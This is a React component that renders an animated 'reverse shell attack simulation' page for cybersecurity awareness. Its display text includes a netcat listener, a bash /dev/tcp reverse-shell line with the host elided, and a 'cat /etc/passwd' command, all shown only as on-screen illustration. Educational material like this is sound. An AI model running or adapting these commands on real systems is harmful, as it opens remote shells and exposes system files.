import { motion } from "framer-motion";
import { useEffect, useState } from "react";

interface Terminal {
  id: number;
  x: number;
  y: number;
  opacity: number;
  scale: number;
  duration: number;
}

export default function ReverseShellAnimation() {
  const [terminals, setTerminals] = useState<Terminal[]>([]);
  const terminalIdRef = { current: 0 };

  useEffect(() => {
    const interval = setInterval(() => {
      setTerminals((prev) => {
        const newTerminal: Terminal = {
          id: terminalIdRef.current++,
          x: Math.random() * 100,
          y: 100,
          opacity: 1,
          scale: 1,
          duration: 2 + Math.random() * 1,
        };
        return [...prev, newTerminal].slice(-15);
      });
    }, 300);

    return () => clearInterval(interval);
  }, []);

  return (
    <section className="relative py-24 md:py-32 bg-background overflow-hidden min-h-screen flex items-center justify-center">
      {/* Animated grid background */}
      <div className="absolute inset-0 opacity-20">
        <div className="absolute inset-0 bg-gradient-to-b from-primary/10 via-transparent to-secondary/10" />
      </div>

      {/* Terminal windows */}
      <div className="absolute inset-0 pointer-events-none">
        {terminals.map((term) => (
          <motion.div
            key={term.id}
            initial={{ x: `${term.x}%`, y: `${term.y}%`, opacity: 0, scale: 0 }}
            animate={{ y: "-100%", opacity: [1, 1, 0], scale: [1, 1, 0.5] }}
            transition={{ duration: term.duration, ease: "easeInOut" }}
            className="absolute w-24 h-16 border-2 border-primary/50 bg-background/40 backdrop-blur-sm p-2 rounded-sm"
          >
            <div className="text-xs font-mono text-primary/60 leading-tight">
              <div>root@shell:~#</div>
              <div className="text-secondary/50">connecting...</div>
            </div>
          </motion.div>
        ))}
      </div>

      {/* Central Content */}
      <div className="relative z-10 container px-6 md:px-12 text-center max-w-4xl">
        <motion.div
          initial={{ opacity: 0, y: 30 }}
          whileInView={{ opacity: 1, y: 0 }}
          viewport={{ once: true }}
          transition={{ duration: 0.8 }}
        >
          <div className="mb-6 inline-block">
            <motion.div
              animate={{ rotateZ: [0, 5, -5, 0] }}
              transition={{ duration: 3, repeat: Infinity }}
              className="border-2 border-accent px-4 py-2 text-xs font-bold tracking-widest uppercase"
            >
              <span className="text-accent">⚠</span> REVERSE SHELL ATTACK SIMULATION
            </motion.div>
          </div>

          <h2 className="text-5xl md:text-7xl font-serif font-black neon-primary mb-6">
            SYSTEM BREACH DETECTED
          </h2>

          <motion.div
            animate={{ opacity: [0.5, 1, 0.5] }}
            transition={{ duration: 2, repeat: Infinity }}
            className="text-lg font-mono mb-12 p-6 bg-black/30 border-l-4 border-primary"
          >
            <div className="text-primary font-bold mb-2">$ whoami</div>
            <div className="text-secondary mb-4">attacker@localhost</div>
            <div className="text-primary font-bold mb-2">$ cat /etc/passwd</div>
            <div className="text-accent text-sm leading-relaxed">
              <motion.span
                animate={{ opacity: [0, 1] }}
                transition={{ duration: 0.5, repeat: Infinity, repeatDelay: 0.3 }}
              >
                |
              </motion.span>
              Establishing reverse shell connection...
              <br />
              [+] Payload executed successfully
              <br />
              [+] Waiting for command input...
            </div>
          </motion.div>

          <motion.p
            initial={{ opacity: 0 }}
            whileInView={{ opacity: 1 }}
            viewport={{ once: true }}
            transition={{ delay: 0.4 }}
            className="text-lg text-muted-foreground font-mono max-w-2xl mx-auto mb-8"
          >
            A reverse shell attack occurs when an attacker executes code on a target system that initiates a connection back to the attacker's machine, allowing remote command execution. This animation demonstrates the concept of network penetration and the importance of cybersecurity.
          </motion.p>

          {/* Animated code blocks */}
          <div className="grid md:grid-cols-2 gap-6 mb-12">
            <motion.div
              initial={{ opacity: 0, x: -20 }}
              whileInView={{ opacity: 1, x: 0 }}
              viewport={{ once: true }}
              transition={{ delay: 0.2 }}
              className="p-6 bg-card/40 border-2 border-secondary/30 text-left overflow-x-auto"
            >
              <div className="text-xs font-mono text-secondary/50 mb-2">attacker.py</div>
              <pre className="text-xs font-mono text-secondary leading-relaxed">
{`nc -lvnp 4444
listening on port 4444...`}
              </pre>
            </motion.div>

            <motion.div
              initial={{ opacity: 0, x: 20 }}
              whileInView={{ opacity: 1, x: 0 }}
              viewport={{ once: true }}
              transition={{ delay: 0.3 }}
              className="p-6 bg-card/40 border-2 border-accent/30 text-left overflow-x-auto"
            >
              <div className="text-xs font-mono text-accent/50 mb-2">payload.sh</div>
              <pre className="text-xs font-mono text-accent leading-relaxed">
{`bash -i > /dev/tcp/.../4444
0>&1`}
              </pre>
            </motion.div>
          </div>

          <motion.div
            animate={{ boxShadow: ["0 0 10px #ff00ff", "0 0 30px #00ffff", "0 0 10px #ff00ff"] }}
            transition={{ duration: 2, repeat: Infinity }}
            className="inline-block p-6 border-2 border-primary"
          >
            <p className="text-sm font-mono text-primary uppercase font-bold tracking-widest">
              [SECURITY AWARENESS] This is a cybersecurity educational demonstration
            </p>
          </motion.div>
        </motion.div>
      </div>

      {/* Floating particles */}
      {[...Array(8)].map((_, i) => (
        <motion.div
          key={`particle-${i}`}
          initial={{ x: Math.random() * 100 + "%", y: "100%", opacity: 0 }}
          animate={{ y: "-100%", opacity: [0, 0.5, 0] }}
          transition={{ duration: 4 + Math.random() * 2, repeat: Infinity, delay: i * 0.3 }}
          className="absolute w-1 h-1 bg-primary rounded-full pointer-events-none"
        />
      ))}
    </section>
  );
}
